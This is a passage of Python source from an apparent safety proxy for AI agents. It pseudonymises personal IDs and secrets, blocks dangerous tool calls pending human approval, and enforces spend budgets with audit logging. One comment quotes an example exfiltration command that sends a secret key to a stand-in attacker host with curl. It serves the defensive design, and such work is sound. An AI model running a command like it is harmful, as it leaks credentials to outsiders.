        green light for a check of the attachments."""
        n = Pseudonyms.media_count(ctx.raw_body or b"")
        if not n:
            return ""
        what = f"{n} attachment{'s' if n > 1 else ''} (images, PDFs, audio or other files) it cannot read for personal IDs"
        if not warn_only and getattr(self.settings, "personal_id_media", "refuse") == "refuse":
            return what
        self._note_unread(ctx, what)
        return ""

    def _media_told(self, key: str) -> None:
        self.media_noted[key] = None
        while len(self.media_noted) > self._MEDIA_NOTED_KEPT:
            self.media_noted.popitem(last=False)

    def _note_unread(self, ctx: CallContext, what: str, rest: str = "; text was checked") -> None:
        if ctx.session_id not in self.media_noted:
            self._media_told(ctx.session_id)
            were = " that was not checked" if what[:2] in ("1 ", "a ") else " that were not checked"
            row = {"id": new_id("sg_"), "created_ms": now_ms(), "session_id": ctx.session_id, "step_id": None,
                   "actor_id": ctx.actor_id, "label": "personal_data", "rule_id": "X09", "severity": INFO,
                   "source": "rule", "suspected": False,
                   "summary": f"Sent {what.replace(' it cannot read', were)}{rest}",
                   "evidence": None, "disposition": "noted", "feedback": None}
            self._enqueue(("call", lambda: self._persist_note(ctx, row)))

    async def pseudonymise(self, ctx: CallContext, body: bytes) -> tuple[bytes, Block | None]:
        """X09 replace: the request body with each identifier swapped for its placeholder. Fail-closed like the
        refusal: a body that cannot be rewritten, or that still holds an identifier afterwards (inside an
        attached file, say), is refused instead of sent."""
        table = ctx.pseudo
        try:
            if table is None:
                raise ValueError("no placeholder table")
            if len(body) > self._ID_SCAN_LIMIT:
                new, found = body, "more text than it can check in one call"
            else:
                # AUD-81: replacing, and each look at what is left, have the time one look has where calls are refused. Together they
                # took an ordinary text of 2 MB over it
                def in_time(look: Callable[..., Any], *args: Any, **kw: Any) -> Any:
                    with within(self._ID_SCAN_SECONDS):
                        return look(*args, **kw)

                def replaced() -> tuple[bytes, list[str]]:
                    out = in_time(table.rewrite_request, body)
                    pieces = table.ids and self._holds_files(ctx)
                    text = in_time(table.readable_text, out, pieces, split=table.ids)
                    spans = in_time(personal_id_spans, text, self._ID_SCAN_LIMIT) if table.ids else []
                    if spans:  # a number whose label sits in the next string ({"field": "TFN", "value": ...})
                        for a, b, code in spans:
                            table.placeholder(text[a:b], code)
                        out = in_time(table.rewrite_request, body)  # known numbers are replaced wherever they are
                        text = in_time(table.readable_text, out, pieces, split=table.ids)
                    left = in_time(find_personal_ids, text, self._ID_SCAN_LIMIT) if table.ids else []
                    if table.secrets and in_time(secret_spans, text, self._ID_SCAN_LIMIT):
                        left = [*left, "credential"]
                    if not left:  # the later checks and the record see what was sent: placeholders
                        req = ctx.request
                        req.new_user_text = in_time(table.replace_text, req.new_user_text)
                        for r in req.tool_results:
                            r.text = in_time(table.replace_text, r.text)
                    return out, left

                new, left = await asyncio.to_thread(replaced) if len(body) > self._ID_SCAN_INLINE else replaced()
                found = f"{listed(left)} it could not replace" if left else ""
        except Exception as exc:
            if table is not None and table.ids and isinstance(exc, TooSlow):
                new, found = body, self._TOO_SLOW
            elif table is not None and table.ids and isinstance(exc, (ValueError, RecursionError)) and not Pseudonyms.is_json(body):
                try:  # nothing in it can be replaced: it goes only as an upload whose text was looked through, with files let go
                    new, found = body, self._unread_body(body, not self._holds_files(ctx), ctx) if body.strip() else ""
                    if not found and table.secrets and secret_spans(body.decode("utf-8", "replace").replace("\x00", ""), len(body)):
                        found = "a credential it could not replace"
                except Exception:  # noqa: BLE001
                    found = "data it could not check"
            elif table is not None and not table.ids:
                # only credentials were to be replaced, in a body Python cannot read as JSON (nested too deep):
                # it goes as it is when no credential is in it at all, else it is refused
                try:
                    raw = body.decode("utf-8", "replace").replace("\x00", "")  # UTF-16 inside a form
                    if isinstance(exc, TooSlow):
                        raise exc
                    with within(self._ID_SCAN_SECONDS):
                        found = "a credential it could not replace" if secret_spans(raw, len(raw)) else ""
                except TooSlow:  # read as it stands: looked through in codes, it took too long
                    found = "a credential it could not replace" if secrets_as_written(raw) else ""
                except Exception:  # noqa: BLE001
                    found = "data it could not check"
                new = body
            else:
                log.exception("personal data replacement failed; refusing the call (fail-closed)")
                new, found = body, "data it could not check"
        if found:
            self.stats["personal_data_blocked"] = self.stats.get("personal_data_blocked", 0) + 1
            return body, Block(self._not_sent(found), "personal_data", "X09", detail=found)
        if new != body:
            self.stats["personal_data_replaced"] = self.stats.get("personal_data_replaced", 0) + 1
            if table is not None and table.secrets and any(ph.startswith("[SECRET_") for ph in table.to_value):
                self.stats["secrets_replaced"] = self.stats.get("secrets_replaced", 0) + 1
        return new, None

    def dashboard_link(self) -> str:
        """The dashboard address as a person can open it (a server bound to every interface is reached locally)."""
        url = self.settings.dashboard_url
        for any_host in ("//0.0.0.0:", "//[::]:"):
            url = url.replace(any_host, "//127.0.0.1:")
        return url.rstrip("/")

    @staticmethod
    def _mode(g: Guardrails, rule_id: str) -> str:
        return g.rule_modes.get(rule_id) or g.mode

    # ------------------------------------------------------------------ what each task is doing (the agent office)
    def call_sent(self, ctx: CallContext) -> None:
        self.activity.sent(ctx.session_id, ctx.actor_id, id(ctx))
        self._publish_activity(ctx)

    def call_over(self, ctx: CallContext) -> None:
        """The call ended without an answer to read: the agent hung up, or the connection broke."""
        if self.activity.over(ctx.session_id, id(ctx)):
            self._publish_activity(ctx)

    def _note_activity(self, ctx: CallContext, acc: ResponseAccumulator, *, failed: bool, stopped: bool) -> None:
        try:
            self.activity.over(ctx.session_id, id(ctx))
            if stopped:
                self.activity.did(ctx.session_id, "stopped")
            elif failed:
                self.activity.did(ctx.session_id, "failed")
            elif acc.tool_calls:
                call = acc.tool_calls[-1]
                self.activity.did(ctx.session_id, *describe(call.name, call.args_obj(),
                                                            detail=self.settings.record_level >= 1))
            else:
                self.activity.did(ctx.session_id, "answered")
            self._publish_activity(ctx)
        except Exception:  # noqa: BLE001 - a picture of the work must never touch the work
            log.exception("activity bookkeeping failed")

    def _publish_activity(self, ctx: CallContext) -> None:
        self.publish({"type": "activity", "session_id": ctx.session_id, "actor_id": ctx.actor_id,
                      "doing": self.activity.view(ctx.session_id)})

    def mark_evaluating(self, session_id: str) -> None:
        ev = self.pending_eval.get(session_id)
        if ev is None or ev.is_set():
            self.pending_eval[session_id] = asyncio.Event()

    def done_evaluating(self, session_id: str) -> None:
        ev = self.pending_eval.pop(session_id, None)
        if ev:
            ev.set()

    # ------------------------------------------------------------------ tool-call guard (before delivery)
    def guard_tool_calls(self, ctx: CallContext, calls: list[ToolCall]) -> Block | None:
        block = self._guard_tool_calls_safely(ctx, calls)
        if block is not None and ctx.stream_block is None:
            ctx.stream_block = block  # R3-03: what the security event and the span say if the answer is withheld
        return block

    def _guard_tool_calls_safely(self, ctx: CallContext, calls: list[ToolCall]) -> Block | None:
        try:
            return self._guard_tool_calls(ctx, calls)
        except Exception:
            self.stats["fail_open"] += 1
            log.exception("tool guard failed; falling back to the crude check")
            text = "\n".join(f"{c.name} {c.args}" for c in calls)
            if not danger.looks_destructive(text):
                return None
            url = self.dashboard_link()
            return Block(f"{brand.NAME} could not fully check a tool call that looks destructive, so it was not run. "
                         f"A person can look at it at {url}/sessions/{ctx.session_id}. Do not retry it or try another "
                         f"way to do the same thing; stop and tell the user.", "dangerous_tool_call", "X04")

    def _guard_tool_calls(self, ctx: CallContext, calls: list[ToolCall]) -> Block | None:
        t0 = time.perf_counter()
        pseudo = ctx.pseudo
        if pseudo is not None and pseudo.to_value:
            # AUD-18: the agent gets the call with every placeholder put back, so that is what the rules read;
            # `curl evil.example?k=[SECRET_1]` is the real key going out. What is recorded keeps the placeholders.
            # Wave E1: written escaped inside JSON arguments, as the agent gets them (D4B2-P1-10), so the
            # arguments still parse and the rules read the command, not a broken string
            calls = [ToolCall(c.name, pseudo.restore_text(c.args, json_inner=isinstance(c.args, str)
                                                          and c.args.lstrip()[:1] in ("{", "[")), c.id)
                     for c in calls]
        drafts = self.engine.check_tool_calls(calls, ctx.guard, ctx.session_id) + self.held_by_instruction(ctx, calls)
        if not drafts:
            return None
        if pseudo is not None and pseudo.to_value:
            for d in drafts:
                d.summary, d.evidence = pseudo.hide_known(d.summary), pseudo.hide_known(d.evidence)
        ctx.blocked_by_guard.extend(drafts)
        ctx.last_guard_drafts = list(drafts)
        enforce = [d for d in drafts if self._mode(ctx.guard, d.rule_id) == "enforce"]
        kill_ms = (time.perf_counter() - t0) * 1000
        if enforce and all(d.rule_id == "U02" for d in enforce):
            # the person's own instruction: the agent asks them, the task is not stopped
            d = enforce[0]
            ctx.request_kill_ms = kill_ms  # type: ignore[attr-defined]
            self.said_waiting[ctx.session_id] = ctx.said_key or (ctx.actor_id, ctx.project or "")
            self.said_waiting.move_to_end(ctx.session_id)
            while len(self.said_waiting) > self._SAID_KEPT:
                self.said_waiting.popitem(last=False)
            return Block(f"{brand.NAME} held a tool call before it ran: {sentence(d.summary)} Nothing was run. Ask the user "
                         f"now whether to go ahead and wait for their answer; do not try another way to do the same "
                         f"thing. A person can also allow it at {self.dashboard_link()}.", "dangerous_tool_call", "U02")
        if enforce:
            d = enforce[0]
            self.paused_sessions[ctx.session_id] = PauseInfo(f"blocked: {d.summary}", "rule", d.rule_id, now_ms())
            self.session_light[ctx.session_id] = "red"
            ctx.request_kill_ms = kill_ms  # type: ignore[attr-defined]
            tg = " or in Telegram" if self.settings.telegram_bot_token and self.settings.telegram_chat_id else ""
            return Block(f"{brand.NAME} blocked a dangerous tool call before it ran: {sentence(d.summary)} Nothing was run. "
                         f"A person must approve it at {self.dashboard_link()}{tg}. Do not retry it or try "
                         f"another way to do the same thing; stop and tell the user.", "dangerous_tool_call", d.rule_id)
        return None

    # ------------------------------------------------------------------ human approval of a held call
    def approvals_on(self) -> bool:
        return self.settings.approval_wait_s > 0

    async def wait_for_approval(self, ctx: CallContext, calls: list[ToolCall], block: Block) -> Block | None:
        """Hold a blocked dangerous call until a person allows it once. None = allowed (deliver the call);
        otherwise the Block to send. Timeout, denial or any error means it is not run."""
        import hashlib
        import secrets

        ttl = max(1, min(int(self.settings.approval_wait_s), 300))
        call_text = "\n".join(f"{c.name} {c.args}" for c in calls)
        # every finding on these calls: the person sees them all, and Allow once covers them all
        drafts = list(ctx.last_guard_drafts) or [d for d in ctx.blocked_by_guard if d.rule_id == block.rule_id]
        summaries = list(dict.fromkeys(d.summary for d in drafts))
        items, preview, complete = approval_calls(calls)
        a = Approval(id=secrets.token_urlsafe(9), session_id=ctx.session_id, agent=ctx.actor_name,
                     project=ctx.project, rule_id=block.rule_id,
                     summary="; ".join(summaries) if summaries else block.code, tool=calls[0].name if calls else "",
                     preview=preview, call_hash=hashlib.sha256(call_text.encode()).hexdigest()[:16],
                     created_ms=now_ms(), expires_ms=now_ms() + ttl * 1000,
                     future=asyncio.get_running_loop().create_future(), calls=items, complete=complete,
                     actor_id=ctx.actor_id, machine=ctx.machine,
                     rules=tuple(dict.fromkeys([block.rule_id or "", *(d.rule_id for d in drafts)])))
        a.wants = self.approval_wants(a)
        many = f"{len(items)} calls at once. " if len(items) > 1 else ""
        alert = Alert(
            kind="approval", agent=ctx.actor_name, label="policy_violation", rule_id=block.rule_id or "X04",
            rule_name=RULES.get(block.rule_id or "X04", {}).get("name", "Dangerous tool call"),
            summary=f"{a.summary}: {many}{a.preview}", session_id=ctx.session_id, signal_id=None, spent_usd=0.0,
            saved_usd=0.0, kill_ms=None, dashboard_url=f"{self.dashboard_link()}/approvals",
            project=ctx.project, approval_id=a.id, expires_s=ttl, approval_whole=complete,
            approval_wants=a.wants)
        a.telegram_ok = TelegramChannel.approval_fits(alert)
        self.approvals[a.id] = a
        decision = "expired"
        try:
            self.publish({"type": "approval", "session_id": ctx.session_id, "agent": ctx.actor_name, "id": a.id})
            self.spawn(self.send_alert(alert))
            decision = await asyncio.wait_for(asyncio.shield(a.future), timeout=ttl)
        except asyncio.TimeoutError:
            decision = "expired"
        except asyncio.CancelledError:
            decision = "cancelled"  # the agent hung up while waiting
            raise
        finally:
            self.approvals.pop(a.id, None)
            if not a.future.done():
                a.future.set_result(decision)
            await self.repo.audit(a.decided_by or "timer", f"approval_{decision}",
                                  {"session": ctx.session_id, "agent": ctx.actor_name, "tool": a.tool,
                                   "call_hash": a.call_hash, "rule": block.rule_id, "policy": ctx.guard.version()})
            self.publish({"type": "approval_done", "session_id": ctx.session_id, "id": a.id, "decision": decision})
        if decision == "allow":
            p = self.paused_sessions.get(ctx.session_id)
            if p and p.by == "rule" and p.rule_id in {d.rule_id for d in drafts} | {block.rule_id}:
                self.paused_sessions.pop(ctx.session_id, None)
                self.session_light[ctx.session_id] = "yellow"
            # D4B2-P0-02: a pause put on while it waited wins over Allow once (an Allow pressed on an old
            # card, or a second before the pause): the call is not run
            stopped = self.pause_block(ctx)
            if stopped is not None:
                await self.repo.audit("system", "approval_overruled_by_pause",
                                      {"session": ctx.session_id, "agent": ctx.actor_name, "call_hash": a.call_hash,
                                       "stop": stopped.code})
                return Block(f"This call was allowed, but a pause came first, so it was not run. {stopped.message}",
                             stopped.code, stopped.rule_id)
            ctx.approved.extend(drafts)
            ctx.blocked_by_guard = [d for d in ctx.blocked_by_guard if d not in drafts]
            return None
        why = ("A person paused it while it waited" if decision == "paused" else
               "A person said no" if decision == "deny" else f"Nobody allowed it within {ttl} seconds")
        return Block(f"{block.message.split('. ')[0]}. {why}, so it was not run. Do not retry it or try another way "
                     f"to do the same thing; stop and tell the user.", block.code, block.rule_id)

    def withdraw_approvals(self, by: str, *, session_id: str | None = None, actor_id: str | None = None,
                           project: str | None = None, machine: str | None = None, everything: bool = False) -> int:
        """D4B2-P0-02: a person pausing a task, an agent, a project, a machine or every agent withdraws the calls
        of theirs still waiting for Allow once: an approval card left open can no longer let one through."""
        n = 0
        for a in list(self.approvals.values()):
            if a.future.done():
                continue
            if everything or (session_id and a.session_id == session_id) or (actor_id and a.actor_id == actor_id) \
                    or (project and a.project and (self.canonical_project(a.project) or a.project) == project) \
                    or (machine and a.machine == machine):
                a.decided_by = by
                a.future.set_result("paused")
                n += 1
        return n

    def approval_wants(self, a: Approval) -> str:
        """What an add-on still wants before this held call may run ("" = one person's Allow once is enough)."""
        for check in self.approval_checks:
            try:
                why = check(a)
            except Exception:  # noqa: BLE001 - not knowing whether it is allowed means it is not
                log.exception("an approval check failed; the call stays on hold")
                why = "It could not be checked who has to agree, so it can only be denied."
            if why:
                return str(why)
        return ""

    def decide_approval(self, approval_id: str, allow: bool, by: str) -> str:
        """First answer wins; ids are single-use. Returns ok | unknown (expired, used or never existed) | unseen |
        wants (an add-on wants more than one person's Allow once: ``Approval.wants`` says what)."""
        a = self.approvals.get(approval_id)
        if a is None or a.future.done():
            return "unknown"
        if allow and (not a.complete or (by == "telegram" and not a.telegram_ok)):
            return "unseen"  # not every held call could be shown there in full: it can only be denied (D3B-P0-01)
        if allow:
            a.wants = self.approval_wants(a)
            if a.wants:
                return "wants"
        a.decided_by = by
        a.future.set_result("allow" if allow else "deny")
        self.answered(a.session_id)
        return "ok"

    # ------------------------------------------------------------------ evaluation (after the response)
    def failed_open(self, exc: BaseException) -> None:
        """A call went on although Haltdog could not check it (fail-open): counted, and in the audit log, one record
        for the first and then at most one every ten minutes."""
        self.stats["fail_open"] += 1
        now = time.monotonic()
        self._open_since_audit += 1
        if self._open_audited is not None and now - self._open_audited < 600:
            return
        self._open_audited, n, self._open_since_audit = now, self._open_since_audit, 0
        self.spawn(self.repo.audit("haltdog", "failed_open", {"calls": n, "error": type(exc).__name__}))

    def evaluate(self, ctx: CallContext, acc: ResponseAccumulator, *, status: int, latency_ms: float,
                 ttft_ms: float | None, stream: bool, error_kind: str | None = None,
                 blocked_stream: bool = False) -> None:
        """Synchronous, in-memory. Decides pauses immediately; persistence happens in the background."""
        t0 = time.perf_counter()
        try:
            self._evaluate(ctx, acc, status=status, latency_ms=latency_ms, ttft_ms=ttft_ms, stream=stream,
                           error_kind=error_kind, t0=t0, blocked_stream=blocked_stream)
        except Exception:  # fail open: never let a rule bug break traffic
            self.stats["fail_open"] += 1
            log.exception("rule evaluation failed; failing open")
        finally:
            self.release_hold(ctx)
            self.done_evaluating(ctx.session_id)
            self._note_activity(ctx, acc, failed=status >= 400 or bool(error_kind or acc.error), stopped=blocked_stream)

    def _evaluate(self, ctx: CallContext, acc: ResponseAccumulator, *, status: int, latency_ms: float,
                  ttft_ms: float | None, stream: bool, error_kind: str | None, t0: float,
                  blocked_stream: bool) -> None:
        acc.finish(ctx.request)
        u = acc.usage
        model = acc.model or ctx.request.model
        cost, estimated = pricing.cost_usd(model, input_tokens=u.input_tokens, output_tokens=u.output_tokens,
                                           cache_read_tokens=u.cache_read_tokens,
                                           cache_write_tokens=u.cache_write_tokens,
                                           cache_write_1h_tokens=u.cache_write_1h_tokens, searches=u.searches,
                                           times=pricing.rate(model, u.tier or ctx.request.tier, u.geo or ctx.request.geo),
                                           extra=self.price_extra)
        estimated = estimated or not u.reported
        if status >= 400 and not u.reported:
            cost = 0.0
        if ctx.billing == "local":  # your own hardware: tokens are counted, dollars are not invented
            cost, estimated = 0.0, False
        tps = None
        if stream and ttft_ms is not None and u.output_tokens and latency_ms > ttft_ms:
            tps = round(u.output_tokens / ((latency_ms - ttft_ms) / 1000), 1)
        if error_kind != "busy":  # Haltdog's own connections were all in use: not the provider's fault (D3-P1-10)
            self.health.record(ctx.provider, model, status, ttft_ms=ttft_ms, latency_ms=latency_ms,
                               tokens_per_s=tps, error_kind=error_kind)

        all_before = self._global_spent()
        self.cost_today[ctx.actor_id] = self.cost_today.get(ctx.actor_id, 0.0) + cost
        global_over = None
        gb = self.global_budget_today()
        if gb > 0 and all_before < gb <= all_before + cost:
            global_over = SignalDraft("B06", CRITICAL, f"All agents together reached today's total budget of "
                                      f"{self.money(gb)}; every agent is stopped until {self.midnight_words()}", scope="global")
        if status < 400 and not error_kind:
            self.counted.add(ctx.actor_id)
        if cost > 0:
            self._tell_spend(ctx, cost)
        self.release_hold(ctx)
        if cost > 0:
            prev = self.call_cost.get(ctx.actor_id)
            self.call_cost[ctx.actor_id] = cost if prev is None else prev * 0.8 + cost * 0.2
        if status < 400 and not error_kind:
            self._note_input(ctx)
        project_over = None
        if ctx.project:
            before = self.cost_today_project.get(ctx.project, 0.0)
            self.cost_today_project[ctx.project] = before + cost
            budget = self.project_budget(ctx.project)
            if budget > 0 and before < budget <= before + cost:
                project_over = SignalDraft("B05", CRITICAL, f"Project '{ctx.project}' reached its daily budget of "
                                           f"{self.money(budget)}; only this project is stopped", scope="project")
        customer_over = self._count_customer(ctx, cost)
        seq = self.session_seq.get(ctx.session_id, 0) + 1
        self.session_seq[ctx.session_id] = seq
        self.session_last[ctx.session_id] = time.time()
        prior_light = self.session_light.get(ctx.session_id, "green")

        drafts: list[SignalDraft] = list(ctx.blocked_by_guard) + list(ctx.approved)
        progress = None
        if status < 400:
            step = StepInput(
                session_id=ctx.session_id, actor_id=ctx.actor_id, request=ctx.request, tool_calls=acc.tool_calls,
                output_text=acc.text, stop_reason=acc.stop_reason,
                input_tokens=u.input_tokens + u.cache_read_tokens + u.cache_write_tokens,
                output_tokens=u.output_tokens, cached_tokens=u.cache_read_tokens, cost_usd=cost, status_code=status,
                actor_cost_today=self.cost_today.get(ctx.actor_id, 0.0), project=ctx.project,
                demo=ctx.provider in DEMO_NAMES,
            )
            more, progress = self.engine.evaluate(step, ctx.guard)
            if ctx.billing == "local":
                # D4B1-P1-07: dollar budgets never stop your own hardware. An agent over its budget from paid calls
                # was "stopped" by B01 on each local call too, and three of those paused the whole agent.
                more = [d for d in more if d.rule_id not in GATE_HELD]
            drafts.extend(more)
        if project_over is not None and "B05" not in ctx.guard.disabled_rules:
            drafts.append(project_over)
        if customer_over is not None and "B03" not in ctx.guard.disabled_rules:
            drafts.append(customer_over)
        if global_over is not None and "B06" not in self.guardrails_for("").disabled_rules:
            # D4B1-P1-04: every agent stopping is the news, ahead of this agent's own budget crossed by the same call
            at = next((i for i, d in enumerate(drafts) if d.rule_id in ("B01", "B03", "B05")), len(drafts))
            drafts.insert(at, global_over)
        rule_ms = (time.perf_counter() - t0) * 1000
        self.stats["rule_ms_max"] = max(self.stats["rule_ms_max"], rule_ms)
        self.stats["requests"] += 1

        decisions = []
        st = self.engine.state(ctx.session_id)
        light = prior_light
        stopped_this_step = False
        for d in drafts:
            mode = self._mode(ctx.guard, d.rule_id)
            already_blocked = d in ctx.blocked_by_guard
            if d in ctx.approved:
                # a person allowed this call once: on the record, no stop, no second alert
                decisions.append((d, "approved", 0.0))
                light = "yellow" if light == "green" else light
                continue
            if d.severity == CRITICAL:
                if already_blocked:
                    disposition = "blocked" if mode == "enforce" else ("shadow" if mode == "shadow" else "alerted")
                elif mode == "enforce":
                    disposition = "paused"
                elif mode == "shadow":
                    disposition = "shadow"
                else:
                    disposition = "alerted"
                if disposition == "shadow":
                    light = "yellow" if light == "green" else light
                else:
                    light = "red"
            elif d.severity == WARN:
                disposition = "alerted"
                light = "yellow" if light == "green" else light
            else:
                disposition = "logged"
                if d.suspected and light == "green":
                    light = "yellow"
            saved = 0.0
            if disposition in ("paused", "blocked") and stopped_this_step:
                # a second reason on the same step is recorded, but it is not a second stop or a second alert
                disposition = "also"
            if disposition in ("paused", "blocked") and not stopped_this_step:
                # one stop per step: the first critical signal (engine order puts loops before spend) is the reason
                stopped_this_step = True
                # a blocked dangerous action is about what was prevented, not money: no saved-dollars claim
                saved = 0.0 if d.label == "policy_violation" else self._saved_estimate(ctx, st)
                info = PauseInfo(d.summary, "rule", d.rule_id, now_ms())
                if d.rule_id in GATE_HELD:
                    pass  # held by the gate's budget check until midnight UTC or a raise
                elif d.rule_id == "U02":
                    pass  # the person's own instruction: the agent asks them, the task goes on
                elif d.scope == "actor":
                    self.paused_actors[ctx.actor_id] = info
                elif d.scope == "project" and ctx.project:
                    self.paused_projects[ctx.project] = info
                    self.spawn(self._save_paused_projects())
                elif not already_blocked or ctx.session_id not in self.paused_sessions:
                    self.paused_sessions[ctx.session_id] = info
                # stops are counted per agent, or per agent within a project when the project is known
                key = f"{ctx.actor_id}@{ctx.project}" if ctx.project else ctx.actor_id
                q = self.recent_pauses.setdefault(key, deque(maxlen=10))
                q.append(time.time())
                if (d.scope == "project" and ctx.project) or d.scope == "global":
                    pass  # the gate's project or total budget check already holds it
                elif d.rule_id in ("U02", "B03"):
                    q.pop()  # the agent asks the person, or one customer is held: not a stop of the agent
                elif ctx.provider in DEMO_NAMES:
                    q.pop()  # the built-in demo stops every time: a fourth run in an hour is no reason to pause its agent
                elif len([t for t in q if time.time() - t < 3600]) >= 3:
                    reason = "stopped 3 times within an hour"
                    if ctx.project and ctx.project not in self.paused_projects:
                        # contain it: this client's project stops, the same agent's other projects keep running
                        self.paused_projects[ctx.project] = PauseInfo(reason, "rule", d.rule_id, now_ms())
                        self.spawn(self._save_paused_projects())
                    elif not ctx.project and ctx.actor_id not in self.paused_actors:
                        self.paused_actors[ctx.actor_id] = PauseInfo(reason, "rule", d.rule_id, now_ms())
                        self.spawn(self.repo.update_actor(ctx.actor_id, paused=True, pause_reason=reason))
            decisions.append((d, disposition, saved))
        self.session_light[ctx.session_id] = light

        kill_ms = getattr(ctx, "request_kill_ms", None)
        if kill_ms is None:
            kill_ms = rule_ms
        record = self._step_record(ctx, acc, model=model, seq=seq, status=status, cost=cost, estimated=estimated,
                                   latency_ms=latency_ms, ttft_ms=ttft_ms, tps=tps, rule_ms=rule_ms,
                                   stream=stream, error_kind=error_kind or acc.error, progress=progress,
                                   blocked=blocked_stream)
        withheld = ctx.stream_block if blocked_stream else None
        if withheld is not None:
            self.security_event(ctx, withheld, "cut" if ctx.stream_cut else "blocked", span=False)
        if self.otel is not None:
            try:
                self.otel.add_call(
                    session_id=ctx.session_id, agent=ctx.actor_name, provider=ctx.provider,
                    request_model=ctx.request.model, response_model=acc.model, start_s=ctx.wall_start,
                    end_s=time.time(), status=status, stop_reason=acc.stop_reason, input_tokens=u.input_tokens,
                    output_tokens=u.output_tokens, cache_read_tokens=u.cache_read_tokens,
                    cache_write_tokens=u.cache_write_tokens, cost_usd=cost, estimated=estimated, light=light,
                    signals=[d.rule_id for d, _, _ in decisions], stopped=stopped_this_step or blocked_stream,
                    project=ctx.project, error=error_kind or acc.error, traceparent=ctx.traceparent,
                    rule_id=(withheld.rule_id or withheld.code) if withheld else None,
                    disposition=("cut" if ctx.stream_cut else "blocked") if withheld else None,
                    reason=withheld.code if withheld else None)
            except Exception:
                log.exception("trace export failed; ignoring")
        self._persist(ctx, record, decisions, light, kill_ms)

    def _saved_estimate(self, ctx: CallContext, st: Any) -> float:
        rate = st.spend_rate_per_min(time.time())
        estimate = rate * 30
        if ctx.guard.daily_budget_usd > 0:
            remaining = max(0.0, ctx.guard.daily_budget_usd - self.cost_today.get(ctx.actor_id, 0.0))
            estimate = min(estimate, remaining)
        return round(estimate, 2)

    def _step_record(self, ctx: CallContext, acc: ResponseAccumulator, **kw: Any) -> dict[str, Any]:
        level = int(self.settings.record_level)
        u = acc.usage
        tool_calls = []
        for c in acc.tool_calls:
            item: dict[str, Any] = {"name": c.name}
            if level >= 1:
                cmd = command_of(c.name, c.args_obj())
                item["summary"] = mask(cmd or c.args, pii=True, limit=160)
            if level >= 2:
                item["args"] = mask(c.args, pii=True, limit=4000)
            tool_calls.append(item)
        evidence: dict[str, Any] = {}
        if level >= 1:
            evidence["results"] = [{"name": r.name, "error": r.is_error, "snippet": mask(r.text, limit=200)}
                                   for r in ctx.request.tool_results][:5]
            if acc.text:
                evidence["reply"] = mask(acc.text, limit=300 if level == 1 else 4000)
        return {
            "id": new_id("st_"), "session_id": ctx.session_id, "seq": kw["seq"], "kind": "model_call",
            "provider": ctx.provider, "model": kw["model"], "status_code": kw["status"], "blocked": kw["blocked"],
            "stream": kw["stream"], "input_tokens": u.input_tokens, "output_tokens": u.output_tokens,
            "cache_read_tokens": u.cache_read_tokens, "cache_write_tokens": u.cache_write_tokens,
            "cost_usd": kw["cost"], "estimated": kw["estimated"], "latency_ms": round(kw["latency_ms"], 1),
            "ttft_ms": round(kw["ttft_ms"], 1) if kw["ttft_ms"] is not None else None,
            "tokens_per_s": kw["tps"], "rule_ms": round(kw["rule_ms"], 3), "stop_reason": acc.stop_reason,
            "error_kind": kw["error_kind"], "progress": kw["progress"], "tool_calls": tool_calls,
            "fingerprints": {"body": ctx.request.body_hash, "prefix": ctx.request.prefix_hash},
            "evidence": evidence, "created_ms": now_ms(),
        }

    # ------------------------------------------------------------------ blocked requests
    def record_block(self, ctx: CallContext, block: Block) -> None:
        now = time.monotonic()
        entry = self.refusals.get(ctx.session_id)
        if entry is None or now - entry[0] >= _REFUSAL_WINDOW_S:
            if ctx.session_id in self._retry_lines:
                self._list_retries(ctx.session_id)
            entry = self.refusals[ctx.session_id] = [now, 0, 0]
            while len(self.refusals) > _REFUSAL_TASKS_KEPT:
                self.refusals.popitem(last=False)
        else:
            self.refusals.move_to_end(ctx.session_id)
        entry[1] += 1
        ctx.refusals = int(entry[1])
        if entry[1] <= _REFUSALS_LISTED:
            self._enqueue(("call", lambda: self._persist_block(ctx, block)))
            self.security_event(ctx, block, "blocked")
            return
        # A retry loop: count it and write one line for the rest of the minute, so a loop of thousands of
        # refused calls cannot fill the database (or the write queue, which never drops a refusal).
        entry[2] += 1
        self.stats["refusals_not_listed"] = self.stats.get("refusals_not_listed", 0) + 1
        if ctx.session_id not in self._retry_lines:
            try:
                timer = asyncio.get_running_loop().call_later(
                    max(0.0, entry[0] + _REFUSAL_WINDOW_S - now), self._list_retries, ctx.session_id)
            except RuntimeError:
                timer = None
            self._retry_lines[ctx.session_id] = (timer, entry, ctx, block)

    def security_event(self, ctx: CallContext, block: Block, disposition: str, *, repeats: int = 0,
                       span: bool = True) -> None:
        """R3-03: a refused call as a security event (eventsink) and, before the provider, an ERROR span."""
        try:
            if self.events is not None:
                from .eventsink import make_event
                self.events.emit(make_event(
                    disposition=disposition, rule_id=block.rule_id, reason=block.code,
                    name=block.message.split(". ")[0], agent=ctx.actor_name, session=ctx.session_id,
                    project=ctx.project, provider=ctx.provider, source="stream" if disposition == "cut" else "proxy",
                    repeats=repeats))
            if span and self.otel is not None and disposition == "blocked" and not repeats:
                self.otel.add_block(session_id=ctx.session_id, agent=ctx.actor_name, provider=ctx.provider,
                                    request_model=ctx.request.model, start_s=ctx.wall_start, end_s=time.time(),
                                    status=429 if block.retry_after else 403, rule_id=block.rule_id or block.code,
                                    disposition=disposition, reason=block.code, project=ctx.project,
                                    traceparent=ctx.traceparent)
        except Exception:  # noqa: BLE001 - recording never gets in a call's way
            log.debug("security event failed", exc_info=True)

    def _list_retries(self, session_id: str) -> None:
        held = self._retry_lines.pop(session_id, None)
        if held is None:
            return
        timer, entry, ctx, block = held
        if timer is not None:
            timer.cancel()
        count = int(entry[2])
        if count:
            self._enqueue(("call", lambda: self._persist_retries(ctx, block, count)))
            self.security_event(ctx, block, "blocked", repeats=count)

    async def _persist_retries(self, ctx: CallContext, block: Block, count: int) -> None:
        await self._ensure_actor_session(ctx)
        await self.repo.add_action({
            "session_id": ctx.session_id, "actor_id": ctx.actor_id, "kind": "reject", "by": "gate",
            "reason": (f"{count} more refused {'call' if count == 1 else 'calls'} within the same minute, not listed "
                       f"one by one: the agent kept retrying after it was stopped ({block.code}). {brand.NAME} "
                       f"answered them more slowly."),
            "rule_id": block.rule_id, "latency_ms": 0})
        await self.repo.meter_add(now_ms(), ctx.actor_id, blocked=count)
        if block.rule_id == "X09":
            await self.repo.audit("rule", "refused", {"session": ctx.session_id, "rule": "X09", "repeats": count,
                                                      "policy": ctx.guard.version()})
        self.publish({"type": "block", "session_id": ctx.session_id, "agent": ctx.actor_name, "code": block.code})

    async def slow_repeat(self, ctx: CallContext) -> None:
